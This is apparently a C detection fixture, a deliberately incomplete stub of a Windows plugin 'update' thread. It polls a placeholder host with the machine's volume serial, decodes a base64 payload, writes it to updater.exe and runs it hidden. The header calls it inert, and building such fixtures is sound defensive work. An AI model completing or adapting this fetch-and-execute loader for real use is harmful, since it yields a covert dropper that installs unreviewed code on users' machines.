/* Detection fixture: inert stub of a plugin "update" thread. The host is a
 * reserved placeholder, decode_blob and parse_field are declared only, and
 * nothing here can run on its own. */
#include <windows.h>
#include <winhttp.h>

static const char kAlphabet[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

BYTE *decode_blob(const char *table, const char *in, DWORD *out_len);
const char *parse_field(const char *json, const char *name);

DWORD WINAPI update_thread(LPVOID arg) {
  DWORD serial = 0;
  GetVolumeInformationA("C:\\", NULL, 0, &serial, NULL, NULL, NULL, 0);
  wchar_t route[64];
  wsprintfW(route, L"/update/%08lx", serial);
  for (;;) {
    HINTERNET s = WinHttpOpen(L"plugin", 0, NULL, NULL, 0);
    HINTERNET c = WinHttpConnect(s, L"update.example.invalid", 80, 0);
    HINTERNET r = WinHttpOpenRequest(c, L"GET", route, NULL, NULL, NULL, 0);
    WinHttpSendRequest(r, NULL, 0, NULL, 0, 0, 0);
    WinHttpReceiveResponse(r, NULL);
    char reply[8192] = {0};
    DWORD got = 0;
    WinHttpReadData(r, reply, sizeof reply - 1, &got);
    const char *field = parse_field(reply, "payload");
    if (field) {
      DWORD n = 0;
      BYTE *data = decode_blob(kAlphabet, field, &n);
      HANDLE h = CreateFileW(L"updater.exe", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
      DWORD written = 0;
      WriteFile(h, data, n, &written, NULL);
      CloseHandle(h);
      ShellExecuteW(NULL, L"open", L"updater.exe", NULL, NULL, SW_HIDE);
    }
    WinHttpCloseHandle(r);
    Sleep(5000);
  }
  return 0;
}
